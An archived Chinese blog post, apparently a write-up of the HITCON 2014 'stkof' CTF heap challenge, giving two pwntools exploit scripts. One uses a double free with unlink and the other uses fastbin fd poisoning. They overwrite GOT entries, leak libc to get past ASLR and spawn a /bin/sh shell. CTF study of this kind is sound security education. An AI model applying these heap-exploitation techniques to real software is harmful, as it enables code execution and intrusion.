---
title: 'strok: double free and fastbin'
author: Chu
blog_name: Chu's BLoG
blog_url: https://sh3ll.me/
source_url: https://sh3ll.me/posts/hitcon-2014-strok
published_at: '2016-09-07'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- Chu
- 网络安全
- 编程开发
summary: Chu 的博客
license: 版权归原作者所有
content_hash: sha256:a3733678b35176ba00fc7171b43ae8beac69730f7819a03a63bdcda59634eef6
---

> **原文标题**：strok: double free and fastbin
> **作者 / 博客**：Chu（[Chu's BLoG](https://sh3ll.me/)）
> **原文链接**：<https://sh3ll.me/posts/hitcon-2014-strok>
> **发布日期**：2016-09-07 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发布时间: 2016-09-07 11:57
更新时间: 2016-09-07 11:57

<https://github.com/hitcon2014ctf/ctf/raw/master/a679df07a8f3a8d590febad45336d031-stkof>

hitcon 2014 上的一道题目，很简单的堆溢出，想到两种解法：

1. double free，很容易想到的解法。伪造 chunk -> free -> unlink，可以实现任意地址写。

```python
#!/usr/bin/env python
# -*- coding:utf-8 -*-

from pwn import *

# context.log_level = "DEBUG"
stkof = ELF("./stkof")
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")
io = process("./stkof")
global_array = 0x0000000000602140

def create(size):
    io.sendline("1")
    io.sendline(str(size))
    io.recv()

def update(index, data):
    io.sendline("2")
    io.sendline(str(index))
    io.sendline(str(len(data)))
    io.send(data)
    io.recv()

def delete(index):
    io.sendline("3")
    io.sendline(str(index))
    io.recv()

def read(index):
    io.sendline("4")
    io.sendline(str(index))
    ret = io.recvline().strip("\n")
    io.recv()
    return ret

# alloc
for i in range(3):
    create(256)

# overflow
payload = "A" * 256 + "A" * 0x10
payload += p64(0) + p64(0x101) + p64(global_array - 0x8) + p64(global_array) + "A" * (256 - 0x20)
payload += p64(0x100) + p64(0x110)
update(1, payload)

gdb.attach(io)

# double free
delete(3)

# 编辑 chunk 2 可以修改 global array，进而任意地址写

io.interactive()
```

2. 利用 fastbin 的特性：溢出位于 fastbin 中的 chunk，改写 fd，这样第二次申请 fastbin 时就可以申请到改写的 fake chunk，造成任意地址写。

```python
# alloc
for i in range(0x1f):
    create(20)

# free
delete(3)

# overflow
payload = "A" * 0x10
payload += p64(0) + p64(0x21) + p64(0x6020f8) + p64(0)
update(2, payload)

# alloc, set the global array to freelist
create(20)
# got ptr of the global array
create(20)

# rewrite the global array
payload = p64(0) * 8
payload += p64(stkof.got.get("atoi")) + p64(stkof.got.get("strlen"))
update(33, payload)

# set strlen.got.plt to puts
# bypass aslr
update(2, p64(stkof.plt.get("puts")))
atoi_addr = unpack(read(1), 'all')
system_addr = atoi_addr + 0xe510
log.success("atoi => {}".format(hex(atoi_addr)))
log.success("system => {}".format(hex(system_addr)))

# set atoi.got.plt to system
update(1, p64(system_addr))

# spawn
io.sendline("/bin/sh\x00")
io.interactive()
```
